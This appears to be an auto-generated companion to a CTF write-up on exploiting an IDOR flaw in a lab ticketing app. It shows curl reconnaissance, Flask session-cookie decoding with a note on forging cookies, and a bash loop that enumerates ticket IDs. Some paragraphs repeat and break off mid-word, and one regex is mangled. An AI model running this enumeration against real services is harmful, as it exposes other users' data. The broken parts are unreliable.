# TicketVault — HackCTF Web Challenge Write-up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-ACA2FD2360D0F736`
> Repository: DHRUV-MULANI/zero-trace-ctf-writeups
> Original path: TicketVault_Writeup.md
> Source: https://github.com/DHRUV-MULANI/zero-trace-ctf-writeups/blob/1d1ac62c4855690109197871d1eea9d5e4b35b71/TicketVault_Writeup.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `idor`
**Platform:** Unknown
**Difficulty:** 

## Description

Target: http://{target_ip}:5000 Category: Web Vulnerability: Insecure Direct Object Reference (IDOR) / Broken Object Level Authorization (BOLA) Flag: <REDACTED_FLAG> Status: Solved

## Concept

Reproduce the documented solution for TicketVault — HackCTF Web Challenge Write-up and recover the flag.

## Objective

Reproduce the documented solution for TicketVault — HackCTF Web Challenge Write-up and recover the flag.

## Prerequisites

- Connectivity was confirmed with a simple request before any testing: Response: The redirect confirmed the app was reachable and that / is gated behind authentication.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 7/7 snippets parsed; none executed.

## Indicators

- 3. Environment & Setup
- 4.1 Enumerating the obvious entry points
- 4.1 Enumerating the obvious entry points (command 2)
- 4.1 Enumerating the obvious entry points (command 3)

## Tools

curl, python, strings, file

## Phases

### analysis: 3. Environment & Setup

Connectivity was confirmed with a simple request before any testing: Response: The redirect confirmed the app was reachable and that / is gated behind authentication.

```bash
curl -s -i -m 15 http://{target_ip}:5000/
```

**Expected:** HTTP/1.1 302 FOUND
Server: gunicorn
Location: /login

### enumeration: 4.1 Enumerating the obvious entry points

Two requests were issued in parallel: one for /login and one for /register. /login returned a full sign-in page. The important finding was not a vulnerability — it was the challenge-provided material, sitting directly in the HTML: /register returned 404 with a themed error page: Note that even the generic 404 page is themed as "Ticket not found". This is a small but useful detail: the app deliberately uses a single 404 concept for "no such ticket", which later becomes a reliable enumeration orac

```bash
curl -s -m 15 http://{target_ip}:5000/login
curl -s -i -m 15 http://{target_ip}:5000/register
```

**Expected:** HTTP/1.1 404 NOT FOUND
Content-Type: text/html; charset=utf-8
Content-Length: 1842

### enumeration: 4.1 Enumerating the obvious entry points (command 2)

Two requests were issued in parallel: one for /login and one for /register. /login returned a full sign-in page. The important finding was not a vulnerability — it was the challenge-provided material, sitting directly in the HTML: /register returned 404 with a themed error page: Note that even the generic 404 page is themed as "Ticket not found". This is a small but useful detail: the app deliberately uses a single 404 concept for "no such ticket", which later becomes a reliable enumeration orac

Documented artifact:

  Demo account
  guest / guest
  Fill in

**Expected:** HTTP/1.1 404 NOT FOUND
Content-Type: text/html; charset=utf-8
Content-Length: 1842

### enumeration: 4.1 Enumerating the obvious entry points (command 3)

Two requests were issued in parallel: one for /login and one for /register. /login returned a full sign-in page. The important finding was not a vulnerability — it was the challenge-provided material, sitting directly in the HTML: /register returned 404 with a themed error page: Note that even the generic 404 page is themed as "Ticket not found". This is a small but useful detail: the app deliberately uses a single 404 concept for "no such ticket", which later becomes a reliable enumeration orac

Documented artifact:
error 404
Ticket not found
That ticket number is not in the vault.

**Expected:** HTTP/1.1 404 NOT FOUND
Content-Type: text/html; charset=utf-8
Content-Length: 1842

### analysis: 4.2 Static asset review

The only JavaScript file referenced by the login page was fetched: Result: no hidden endpoints, no API base URL, no client-side routing, no secrets. The frontend is a plain server-rendered Jinja app. This ruled out "look for the API in the JS bundle" as a strategy and pushed the assessment toward server-side route behavior.

```bash
curl -s -m 15 http://{target_ip}:5000/static/js/app.js
```

### analysis: 4.2 Static asset review (command 2)

The only JavaScript file referenced by the login page was fetched: Result: no hidden endpoints, no API base URL, no client-side routing, no secrets. The frontend is a plain server-rendered Jinja app. This ruled out "look for the API in the JS bundle" as a strategy and pushed the assessment toward server-side route behavior.

```javascript
/* TicketVault · tiny UI helpers */
(function () {
  var fill = document.querySelector("[data-fill-demo]");
  if (fill) {
    fill.addEventListener("click", function () {
      var u = document.querySelector("input[name=username]");
      var p = document.querySelector("input[name=password]");
      if (u) u.value = "guest";
      if (p) p.value = "guest";
      if (p) p.focus();
    });
  }
})();
```

### analysis: 5.1 Logging in

Response:

```bash
curl -s -i -m 15 \
  -c /tmp/tv_cookies.txt \
  -d 'username=guest&password=<REDACTED_SECRET>' \
  http://{target_ip}:5000/login
```

**Expected:** HTTP/1.1 302 FOUND
Location: /tickets
Vary: Cookie
Set-Cookie: session=eyJ1c2VyIjoiZ3Vlc3QifQ.at39Uw.tV09xgRcfCK-jihoDkJtKpoA9kU; HttpOnly; Path=/

### analysis: 5.2 Session token inspection

The cookie has the shape of a Flask signed session: base64url(payload).timestamp.signature. Decoding the payload: This is an important architectural observation: the only thing identifying the user is a value *inside a signed cookie*. Two possible attack paths follow: 1. Forge the cookie — crack or guess SECRET_KEY, sign {"user":"admin"}, become another user. 2. Ignore the cookie's user field — find server-side endpoints that accept an object identifier directly and do not cross-check it against

```bash
python3 -c "import base64; s='eyJ1c2VyIjoiZ3Vlc3QifQ'; \
  print(base64.urlsafe_b64decode(s + '='*(-len(s)%4)).decode())"
```

**Expected:** {"user":"guest"}

### analysis: 6. Phase 3 — Mapping the Ticket Feature

Key parts of the response: Two ticket cards were rendered:

```bash
curl -s -i -m 15 -b /tmp/tv_cookies.txt http://{target_ip}:5000/tickets
```

### analysis: 6. Phase 3 — Mapping the Ticket Feature (command 2)

Key parts of the response: Two ticket cards were rendered:

Documented artifact:
signed in as guest
Your tickets
Every support request currently filed under this account.

### analysis: 6. Phase 3 — Mapping the Ticket Feature (command 3)

Key parts of the response: Two ticket cards were rendered:

Documented artifact:

  Open tickets
  2

### analysis: 7.1 The test

A narrow sweep of IDs around the guest tickets was run:

```bash
for i in $(seq 1035 1060); do
  body=$(curl -s -m 5 -b /tmp/tv_cookies.txt \
    http://{target_ip}:5000/ticket/$i)
  if ! echo "$body" | grep -q 'Ticket not found'; then
    title=$(echo "$body" | grep -oP '(?)[^<]+' | head -1)
    flag=$(echo "$body" | grep -oP 'HackCTF\{[^}]+\}')
    echo "$i | $title | $flag"
  fi
done
```

## Lessons Learned

- "Looks private" is a claim to test, not an observation.
- The listing page being scoped is exactly the setup that makes the unscoped detail page interesting.
- Sequential IDs plus a collection/item route pair is a standing invitation to test BOLA.
- Test your own ID first (control), then an ID you do not own (test).
- Width beats precision in enumeration.
- If IDs are cheap to probe and sequential, map the whole range — the sensitive record is rarely adjacent to yours.

## Source

- Repository: `DHRUV-MULANI/zero-trace-ctf-writeups`
- Path: `TicketVault_Writeup.md`
- Commit: `1d1ac62c4855690109197871d1eea9d5e4b35b71`
- URL: https://github.com/DHRUV-MULANI/zero-trace-ctf-writeups/blob/1d1ac62c4855690109197871d1eea9d5e4b35b71/TicketVault_Writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
